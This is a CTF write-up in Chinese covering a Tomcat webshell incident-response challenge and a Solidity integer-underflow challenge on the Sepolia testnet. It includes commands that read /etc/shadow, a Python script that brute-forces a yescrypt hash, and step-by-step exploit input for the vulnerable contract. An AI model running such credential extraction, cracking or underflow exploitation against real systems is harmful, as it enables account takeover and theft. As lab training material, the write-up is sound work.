## 最终答案

```

flag{CVE-2025-24813}

```

---



# [应急响应] 应急响应-把你mikumiku掉-2



## 题目信息



* **题目**：应急响应-把你mikumiku掉‑2

* **目标**：找到两段字符串并拼成

  `flag{木马连接密码_恶意用户密码}`

* **提示**：恶意用户密码是 **6 位、来自特定字母范围**

---



## 环境说明



* 系统：Ubuntu 24.04.x LTS（题目提供 VM / 靶机）

* 登录：`newstar / newstar`（题面信息）→ `sudo -i` 切到 root，避免权限阻碍。

---



## 解题过程



**总体思路**



1. **定位 WebShell & 连接口令**



   * 搜 WebRoot 下的 JSP；

   * 打开可疑文件，判断“连接密码”的表达方式；

   * **结合访问日志**确认攻击者**实际使用的是哪只木马**，以其“参数名”作为“木马连接密码”。



2. **确定恶意本地用户并爆破其口令**



   * 从 `/etc/shadow` 抠出恶意用户（`mikuu`）的哈希；

   * 根据“**6 位特定范围字母**”限制，**小字母表掩码爆破**；




3. **拼装 flag**



   * `flag{<WebShell连接口令>_<恶意用户明文>}`



---



## Step 1：WebShell 排查 → 确定“木马连接密码”



### 1.1 在 WebRoot 中找可疑 JSP



```bash

ls -la /opt/tomcat/webapps/ROOT

```



**关键发现**：目录下存在两只可疑 JSP：`miku.jsp`、`mikuu.jsp`。



查看内容（摘出关键信息）：



```bash

# miku.jsp

cat /opt/tomcat/webapps/ROOT/miku.jsp

……

String cls = request.getParameter("passwd");

……

```



```bash

# mikuu.jsp

cat /opt/tomcat/webapps/ROOT/mikuu.jsp

……

String cls = request.getParameter("miiikuuu");

……

```



**解释**：这两份 JSP 都是**类加载型 WebShell**：



* 客户端把恶意类**Base64**后作为 HTTP 参数上传；

* 服务器端用 `defineClass` 直接加载执行。

* **连接口令**通常就是**参数名**。



> 直观上，两只马的“口令”分别是：

> `miku.jsp` → **passwd**；`mikuu.jsp` → **miiikuuu**。



### 1.2 结合访问日志，确认**哪只马被实际使用**



```bash

# 在 Tomcat 访问日志里搜这两个文件名

grep -hE 'miku\.jsp|mikuu\.jsp' /opt/tomcat/logs/* 2>/dev/null | tail -n 30

```



**实际输出摘录**：



```

192.168.100.1 - - [17/Oct/2025:04:54:01 +0000] "GET /miku.jsp HTTP/1.1" 500 2244

192.168.100.1 - - [17/Oct/2025:04:54:10 +0000] "POST /miku.jsp HTTP/1.1" 500 2287

192.168.100.1 - - [17/Oct/2025:05:04:57 +0000] "GET /mikuu.jsp HTTP/1.1" 200 3

192.168.100.1 - - [17/Oct/2025:05:05:16 +0000] "POST /mikuu.jsp HTTP/1.1" 200 29

……（大量 POST /mikuu.jsp 均为 200）……

```



**结论**：



* `miku.jsp` 只有 1 次 GET + 1 次 POST 且 **500**（失败）。

* `mikuu.jsp` 则有大量 **POST 200**（成功）。

  因此**攻击者真正使用的是 `mikuu.jsp`**。也就是说，本题的**“木马连接密码”= `miiikuuu`**。




---



## Step 2：恶意用户口令爆破（yescrypt，6 位特定字母）



### 2.1 抽取恶意用户条目



查看 `/etc/shadow`（节选）：



```bash

cat /etc/shadow

……

newstar:$6$k6qXTMHcxaBl551v$7xo8GZkDoo……:20377:……

mikuu:$y$j9T$gCRCetfmd6EZeGuAZkRfn0$uZ/dNiHtjvkJDNfwMoGkJYiOkVV4UW4K0uzNr5FBeO8:20378::::::

```



`mikuu` 的哈希以 **`$y$`** 开头，说明是 **yescrypt**。



题面提示口令为**6 位**特定范围字母）。



只取 `mikuu` 一行，生成输入文件：



```bash

grep -E '^mikuu:' /etc/shadow > /root/u

```




#### 尝试 1：apt 版 `john`（非 jumbo）



```bash

apt update && apt install -y john

john --mask='?l?l?l?l?l?l' /root/u

# 报错：Unknown option: "--mask=?l?l?l?l?l?l"

```



#### 尝试 2：snap 版 `john-the-ripper`



```bash

snap install john-the-ripper

/snap/bin/john-the-ripper --list=formats | grep -i yescrypt

# Error: No format matched requested name 'yescrypt'

```



### 2.2 Python 直接验 yescrypt



根据系列题语义与题面“特定范围”的指引，优先尝试**与主题相关的小字母表**：`{m, i, k, u, o, e}`。



**命令**：



```bash

# 再保险地取一次 mikuu 的 shadow 行

grep '^mikuu:' /etc/shadow > /root/u



# 用 {m,i,k,u,o,e} 做 6 位全组合，命中即拼 flag（木马连接密码=miiikuuu）

ALPH=mikueo python3 - <<'PY'

import os, sys, itertools, crypt, warnings

warnings.filterwarnings("ignore")

h=open('/root/u').read().split(':',2)[1]

alphabet=os.environ.get('ALPH','mikueo')

for tup in itertools.product(alphabet, repeat=6):

    s=''.join(tup)

    if crypt.crypt(s, h) == h:

        print(f"flag{{miiikuuu_{s}}}")

        sys.exit(0)

print("NOT_FOUND")

PY

```



Output:

```bash

<stdin>:1: DeprecationWarning: 'crypt' is deprecated and slated for removal in Python 3.13

flag{miiikuuu_miiiku}

```



## 最终答案

```text

flag{miiikuuu_miiiku}

```

---




# [Misc] 区块链-INTbug

## 题目信息

- **题目名称**: 区块链-INTbug

- **合约地址**: 0xB6748b3B308b382E28438cc72872e2D70369D90b

- **区块链网络**: Sepolia 测试链



## 解题步骤



### 1. 合约分析

```solidity

// SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;



contract SimpleOverflowVault {

    string private flag = "flag{fake_fake_fake}";

   

    mapping(address => bool) public unlocked;

    mapping(address => uint256) public userPoints;

    uint256 public totalPoints;

    mapping(address => uint256) private userSpentPoints;

   

    event PointsAdded(address indexed user, uint256 points);

    event PointsUsed(address indexed user, uint256 points);

   

    constructor() {

        totalPoints = 0;

        userSpentPoints[msg.sender] = 1000;

    }

   

    function addPoints(uint256 points) external {

        require(points > 0, "Points must be greater than 0");

       

        if (userSpentPoints[msg.sender] == 0) {

            userSpentPoints[msg.sender] = 1000;

        }

       

        userPoints[msg.sender] += points;

        totalPoints += points;

       

        emit PointsAdded(msg.sender, points);

    }

   

    function usePoints(uint256 points) external {

        require(points > 0, "Points must be greater than 0");

        require(userPoints[msg.sender] >= points, "Insufficient points");

       

        if (userSpentPoints[msg.sender] == 0) {

            userSpentPoints[msg.sender] = 1000;

        }

       

        userPoints[msg.sender] -= points;

       

        unchecked {

            totalPoints -= points;

            userSpentPoints[msg.sender] -= points;

        }

       

        if (userSpentPoints[msg.sender] > 1000) {

            unlocked[msg.sender] = true;

        }

       

        emit PointsUsed(msg.sender, points);

    }

   

    function getFlag() external view returns (string memory) {

        require(unlocked[msg.sender], "Vault is locked. Trigger integer underflow first!");

        return flag;

    }

   

    function getSpentPoints() external view returns (uint256) {

        return userSpentPoints[msg.sender] == 0 ? 1000 : userSpentPoints[msg.sender];

    }

   

    function resetUser() external {

        uint256 userCurrentPoints = userPoints[msg.sender];

       

        if (userCurrentPoints > 0) {

            unchecked {

                totalPoints -= userCurrentPoints;

            }

            userPoints[msg.sender] = 0;

        }

       

        userSpentPoints[msg.sender] = 1000;

        unlocked[msg.sender] = false;

    }

}

```



#### 关键状态变量

```solidity

string private flag = "flag{fake_fake_fake}";

mapping(address => bool) public unlocked;

mapping(address => uint256) public userPoints;

uint256 public totalPoints;

mapping(address => uint256) private userSpentPoints;

```



#### 核心函数功能

1. `addPoints()` - 添加用户积分

2. `usePoints()` - 使用用户积分

3. `getFlag()` - 获取flag（需要解锁状态）

4. `resetUser()` - 重置用户状态




### 2. 漏洞挖掘

`usePoints()` 函数中的 `unchecked` 代码块：



```solidity

unchecked {

    totalPoints -= points;

    userSpentPoints[msg.sender] -= points;

}



if (userSpentPoints[msg.sender] > 1000) {

    unlocked[msg.sender] = true;

}

```



#### 漏洞原理

1. **初始状态**: 每个用户的 `userSpentPoints` 初始值为 1000

2. **下溢触发**: 当 `points > userSpentPoints[msg.sender]` 时，减法操作发生下溢

3. **数学原理**:

   - 正常情况: `1000 - 1001 = -1`

   - 无符号整数下溢: `1000 - 1001 = 2^256 - 1`

4. **条件满足**: `2^256 - 1 > 1000` 永远为真，触发解锁



**利用工具**:

- Remix IDE

- MetaMask 钱包

- Sepolia 测试网 ETH



### 4. 利用过程

[參考](https://blog.csdn.net/Maolei_NyaRu_/article/details/151724470)




## **步骤1**: 配置环境



### MetaMask 连接到 Sepolia 测试网

- 访问 `https://developer.metamask.io/` 在 `Infura RPC` 中 `Active Endpoints` 找到 `Ethereum Sepolia` 复制 `Ethereum Sepolia` 的 HTTPS 端点

- 在 MetaMask 中 点击 "Add network" 手动添加



```text

网络名称: Sepolia

RPC URL: Ethereum Sepolia 的 HTTPS 端点

链 ID: 11155111

货币符号: ETH

区块浏览器: https://sepolia.etherscan.io

```



### 获取 Sepolia [测试 ETH](https://cloud.google.com/application/web3/faucet/ethereum/sepolia)




##  **步骤2**: 与合约交互

打开 `Remix Desktop`



打开题目附件所在 `week5_intbug_user.sol` 的文件夹 然后在上方点击三角形按钮



在 Remix 界面的最左侧，会看到一列垂直的图标：



点击那个看起来像右下角有个小火箭?(`反正是一个好像四边形的东西`)的图标或者鼠标悬停在图标上会显示 "Deploy & Run Transactions"



点击后，主界面会显示以下内容：

```text

ENVIRONMENT 下拉菜单

ACCOUNT

GAS LIMIT

VALUE

CONTRACT

At Address

```



在 ENVIRONMENT 下拉菜单中，选择 "`Borwser Wallet`"



会弹出一个网页连接请求，点击`Sepolia Testnet - MetaMask` "连接"



然后返回 `Remix Desktop`



"At Address" 输入题目地址 `0xB6748b3B308b382E28438cc72872e2D70369D90b`



点击 "At Address"

打开下方在 `Deployed Contracts` 下方的  `SIMPLEVAULT AT 0X88D...E3C08`



在 `addPoints` 输入 `2000` 然后点击`addPoints`



在 `usePoints` 输入 `1001` 然后点击`usePoints`



然后再点击 `userSpentPoints` 等待一会儿得到

```text

0:

uint256: 115792089237316195423570985008687907853269984665640564039457584007913129639935

````

然后再点击 `getFlag` 等待一会儿得到

```text

0:

string: flag{Good_NewStar2025_Byeeeee!}

```



### 5. 获取Flag

```

flag{Good_NewStar2025_Byeeeee!}

```

---
